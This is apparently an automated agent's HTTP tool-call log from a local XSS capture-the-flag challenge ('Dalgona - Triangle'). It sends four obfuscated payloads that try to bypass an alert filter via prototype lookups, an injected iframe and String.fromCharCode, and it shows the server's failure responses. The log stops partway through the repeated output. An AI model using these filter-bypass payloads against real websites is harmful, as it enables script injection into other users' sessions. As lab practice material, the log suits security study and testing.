# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MpFcvS7qyM2hRBBiHaAzu8k7yR
- **Identifier**: xss_prototype_alert_bypass

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form: {}
fuzztag: true
https: auto
keyword: solution-text
max-body-size: 4096
max-requests: 4
method: GET
query: {}
redirect-times: 3
runtime_id: 67b98911-ec82-4aa2-97b9-c044b3960a29
timeout: 10
url: http://127.0.0.1:32810/page?name={{urlescape({{params(payload)}})}}
variables:
    payload:
        - Object.getPrototypeOf(window).alert.call(window,String.fromCharCode(88,83,83))
        - var f=document.createElement(String.fromCharCode(105,102,114,97,109,101));document.body.appendChild(f);f.contentWindow.alert(String.fromCharCode(88,83,83))
        - window.onerror=null;Object.getPrototypeOf(window).alert.call(window,String.fromCharCode(88,83,83))
        - Object.getOwnPropertyDescriptor(Object.getPrototypeOf(window),String.fromCharCode(97,108,101,114,116))
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 1078,
      "duration_ms": 2202,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "solution-text",
      "keyword_match_count": 1,
      "keyword_matches": [
        "  19 |                 \u003cform class=\"box-form\"\u003e\n  20 |                     \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n  21 |                     \n  22 \u003e                     \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                                        ^~~~~~~~~~~~~~                                                                                                                                                                                                                     \n  23 |                     \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"Object.getPrototypeOf(window).alert.call(window,String.fromCharCode(88,83,83))\"\u003e\n  24 |                 \u003c/form\u003e\n  25 |             \u003c/div\u003e\n"
      ],
      "path": "/page?name=Object.getPrototypeOf%28window%29.alert.call%28window%2CString.fromCharCode%2888%2C83%2C83%29%29",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=Object.getPrototypeOf%28window%29.alert.call%28window%2CString.fromCharCode%2888%2C83%2C83%29%29 HTTP/1.1\r\nHost: 127.0.0.1:32810\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 276,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Mon, 30 Nov 2026 11:54:50 GMT\r\nContent-Length: 1078\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss11.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"Object.getPrototypeOf(window).alert.call(window,String.fromCharCode(88,83,83))\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1835190827.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Mon, 30 Nov 2026 11:54:50 GMT\r\nContent-Length: 1078\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss11.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"Object.getPrototypeOf(window).alert.call(window,String.fromCharCode(88,83,83))\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1234,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32810/page?name=Object.getPrototypeOf%28window%29.alert.call%28window%2CString.fromCharCode%2888%2C83%2C83%29%29"
    },
    {
      "artifact_error": null,
      "body_size": 1155,
      "duration_ms": 2219,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "solution-text",
      "keyword_match_count": 1,
      "keyword_matches": [
        "  19 |                 \u003cform class=\"box-form\"\u003e\n  20 |                     \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n  21 |                     \n  22 \u003e                     \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                                        ^~~~~~~~~~~~~~                                                                                                                                                                                                                     \n  23 |                     \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"var f=document.createElement(String.fromCharCode(105,102,114,97,109,101));document.body.appendChild(f);f.contentWindow.alert(String.fromCharCode(88,83,83))\"\u003e\n  24 |                 \u003c/form\u003e\n  25 |             \u003c/div\u003e\n"
      ],
      "path": "/page?name=var+f%3Ddocument.createElement%28String.fromCharCode%28105%2C102%2C114%2C97%2C109%2C101%29%29%3Bdocument.body.appendChild%28f%29%3Bf.contentWindow.alert%28String.fromCharCode%2888%2C83%2C83%29%29",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=var+f%3Ddocument.createElement%28String.fromCharCode%28105%2C102%2C114%2C97%2C109%2C101%29%29%3Bdocument.body.appendChild%28f%29%3Bf.contentWindow.alert%28String.fromCharCode%2888%2C83%2C83%29%29 HTTP/1.1\r\nHost: 127.0.0.1:32810\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 375,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Mon, 30 Nov 2026 11:54:50 GMT\r\nContent-Length: 1155\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss11.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"var f=document.createElement(String.fromCharCode(105,102,114,97,109,101));document.body.appendChild(f);f.contentWindow.alert(String.fromCharCode(88,83,83))\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3156429508.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Mon, 30 Nov 2026 11:54:50 GMT\r\nContent-Length: 1155\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss11.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"var f=document.createElement(String.fromCharCode(105,102,114,97,109,101));document.body.appendChild(f);f.contentWindow.alert(String.fromCharCode(88,83,83))\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1311,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32810/page?name=var+f%3Ddocument.createElement%28String.fromCharCode%28105%2C102%2C114%2C97%2C109%2C101%29%29%3Bdocument.body.appendChild%28f%29%3Bf.contentWindow.alert%28String.fromCharCode%2888%2C83%2C83%29%29"
    },
    {
      "artifact_error": null,
      "body_size": 1098,
      "duration_ms": 4273,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "solution-text",
      "keyword_match_count": 1,
      "keyword_matches": [
        "  19 |                 \u003cform class=\"box-form\"\u003e\n  20 |                     \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n  21 |                     \n  22 \u003e                     \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                                        ^~~~~~~~~~~~~~                                                                                                                                                                                                                     \n  23 |                     \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"window.onerror=null;Object.getPrototypeOf(window).alert.call(window,String.fromCharCode(88,83,83))\"\u003e\n  24 |                 \u003c/form\u003e\n  25 |             \u003c/div\u003e\n"
      ],
      "path": "/page?name=window.onerror%3Dnull%3BObject.getPrototypeOf%28window%29.alert.call%28window%2CString.fromCharCode%2888%2C83%2C83%29%29",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=window.onerror%3Dnull%3BObject.getPrototypeOf%28window%29.alert.call%28window%2CString.fromCharCode%2888%2C83%2C83%29%29 HTTP/1.1\r\nHost: 127.0.0.1:32810\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 300,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Mon, 30 Nov 2026 11:54:52 GMT\r\nContent-Length: 1098\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss11.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"window.onerror=null;Object.getPrototypeOf(window).alert.call(window,String.fromCharCode(88,83,83))\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2483418575.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Mon, 30 Nov 2026 11:54:52 GMT\r\nContent-Length: 1098\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss11.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"window.onerror=null;Object.getPrototypeOf(window).alert.call(window,String.fromCharCode(88,83,83))\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1254,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32810/page?name=window.onerror%3Dnull%3BObject.getPrototypeOf%28window%29.alert.call%28window%2CString.fromCharCode%2888%2C83%2C83%29%29"
    },
    {
      "artifact_error": null,
      "body_size": 1002,
      "duration_ms": 5032,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "solution-text",
      "keyword_match_count": 1,
      "keyword_matches": [
        "  19 |                 \u003cform class=\"box-form\"\u003e\n  20 |                     \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n  21 |                     \n  22 \u003e                     \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                                        ^~~~~~~~~~~~~~                                                                                                                 \n  23 |                     \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"Object.getOwnPropertyDescriptor(Object.getPrototypeOf(window),String.fromCharCode(97,108,101,114,116))\"\u003e\n  24 |                 \u003c/form\u003e\n  25 |             \u003c/div\u003e\n"
      ],
      "path": "/page?name=Object.getOwnPropertyDescriptor%28Object.getPrototypeOf%28window%29%2CString.fromCharCode%2897%2C108%2C101%2C114%2C116%29%29",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=Object.getOwnPropertyDescriptor%28Object.getPrototypeOf%28window%29%2CString.fromCharCode%2897%2C108%2C101%2C114%2C116%29%29 HTTP/1.1\r\nHost: 127.0.0.1:32810\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 304,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Mon, 30 Nov 2026 11:54:53 GMT\r\nContent-Length: 1002\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss11.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"Object.getOwnPropertyDescriptor(Object.getPrototypeOf(window),String.fromCharCode(97,108,101,114,116))\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3477759278.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Mon, 30 Nov 2026 11:54:53 GMT\r\nContent-Length: 1002\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss11.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"Object.getOwnPropertyDescriptor(Object.getPrototypeOf(window),String.fromCharCode(97,108,101,114,116))\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1158,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32810/page?name=Object.getOwnPropertyDescriptor%28Object.getPrototypeOf%28window%29%2CString.fromCharCode%2897%2C108%2C101%2C114%2C116%29%29"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-2486563792.txt",
  "request_completed_count": 4,
  "request_count": 4,
  "request_sent_count": 4,
  "response_received_count": 4,
  "status_code_distribution": {
    "200": 4
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 4 requests, concurrent=5 ===
[info] [1/4] http://127.0.0.1:32810/page?name=Object.getPrototypeOf%28window%29.alert.call%28window%2CString.fromCharCode%2888%2C83%2C83%29%29 -> status=200, body=1078 bytes, duration=2202ms, keyword=1, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/4] http://127.0.0.1:32810/page?name=var+f%3Ddocument.createElement%28String.fromCharCode%28105%2C102%2C114%2C97%2C109%2C101%29%29%3Bdocument.body.appendChild%28f%29%3Bf.contentWindow.alert%28String.fromCharCode%2888%2C83%2C83%29%29 -> status=200, body=1155 bytes, duration=2219ms, keyword=1, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/4] http://127.0.0.1:32810/page?name=window.onerror%3Dnull%3BObject.getPrototypeOf%28window%29.alert.call%28window%2CString.fromCharCode%2888%2C83%2C83%29%29 -> status=200, body=1098 bytes, duration=4273ms, keyword=1, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/4] http://127.0.0.1:32810/page?name=Object.getOwnPropertyDescriptor%28Object.getPrototypeOf%28window%29%2CString.fromCharCode%2897%2C108%2C101%2C114%2C116%29%29 -> status=200, body=1002 bytes, duration=5032ms, keyword=1, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-2486563792.txt
[info] === Batch Request Summary ===
Total: 4, Sent: 4, Responses: 4, Filtered: 0, Transport errors: 0
Status distribution: map[200:4]

--- Request #1 ---
URL: http://127.0.0.1:32810/page?name=Object.getPrototypeOf%28window%29.alert.call%28window%2CString.fromCharCode%2888%2C83%2C83%29%29
Path: /page?name=Object.getPrototypeOf%28window%29.alert.call%28window%2CString.fromCharCode%2888%2C83%2C83%29%29
HTTPS: false
Status: 200
Size: 1078 bytes
Duration: 2202ms
request #1 packet (preview):
GET /page?name=Object.getPrototypeOf%28window%29.alert.call%28window%2CString.fromCharCode%2888%2C83%2C83%29%29 HTTP/1.1
Host: 127.0.0.1:32810
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1835190827.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 30 Nov 2026 11:54:50 GMT
Content-Length: 1078


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="Object.getPrototypeOf(window).alert.call(window,String.fromCharCode(88,83,83))">
                </form>
            </div>
        </div>
    </html>

Keyword Match [solution-text]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                        ^~~~~~~~~~~~~~                                                                                                                                                                                                                     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="Object.getPrototypeOf(window).alert.call(window,String.fromCharCode(88,83,83))">
  24 |                 </form>
  25 |             </div>


--- Request #2 ---
URL: http://127.0.0.1:32810/page?name=var+f%3Ddocument.createElement%28String.fromCharCode%28105%2C102%2C114%2C97%2C109%2C101%29%29%3Bdocument.body.appendChild%28f%29%3Bf.contentWindow.alert%28String.fromCharCode%2888%2C83%2C83%29%29
Path: /page?name=var+f%3Ddocument.createElement%28String.fromCharCode%28105%2C102%2C114%2C97%2C109%2C101%29%29%3Bdocument.body.appendChild%28f%29%3Bf.contentWindow.alert%28String.fromCharCode%2888%2C83%2C83%29%29
HTTPS: false
Status: 200
Size: 1155 bytes
Duration: 2219ms
request #2 packet (preview):
GET /page?name=var+f%3Ddocument.createElement%28String.fromCharCode%28105%2C102%2C114%2C97%2C109%2C101%29%29%3Bdocument.body.appendChild%28f%29%3Bf.contentWindow.alert%28String.fromCharCode%2888%2C83%2C83%29%29 HTTP/1.1
Host: 127.0.0.1:32810
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3156429508.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 30 Nov 2026 11:54:50 GMT
Content-Length: 1155


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="var f=document.createElement(String.fromCharCode(105,102,114,97,109,101));document.body.appendChild(f);f.contentWindow.alert(String.fromCharCode(88,83,83))">
                </form>
            </div>
        </div>
    </html>

Keyword Match [solution-text]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                        ^~~~~~~~~~~~~~                                                                                                                                                                                                                     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="var f=document.createElement(String.fromCharCode(105,102,114,97,109,101));document.body.appendChild(f);f.contentWindow.alert(String.fromCharCode(88,83,83))">
  24 |                 </form>
  25 |             </div>


--- Request #3 ---
URL: http://127.0.0.1:32810/page?name=window.onerror%3Dnull%3BObject.getPrototypeOf%28window%29.alert.call%28window%2CString.fromCharCode%2888%2C83%2C83%29%29
Path: /page?name=window.onerror%3Dnull%3BObject.getPrototypeOf%28window%29.alert.call%28window%2CString.fromCharCode%2888%2C83%2C83%29%29
HTTPS: false
Status: 200
Size: 1098 bytes
Duration: 4273ms
request #3 packet (preview):
GET /page?name=window.onerror%3Dnull%3BObject.getPrototypeOf%28window%29.alert.call%28window%2CString.fromCharCode%2888%2C83%2C83%29%29 HTTP/1.1
Host: 127.0.0.1:32810
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2483418575.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 30 Nov 2026 11:54:52 GMT
Content-Length: 1098


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
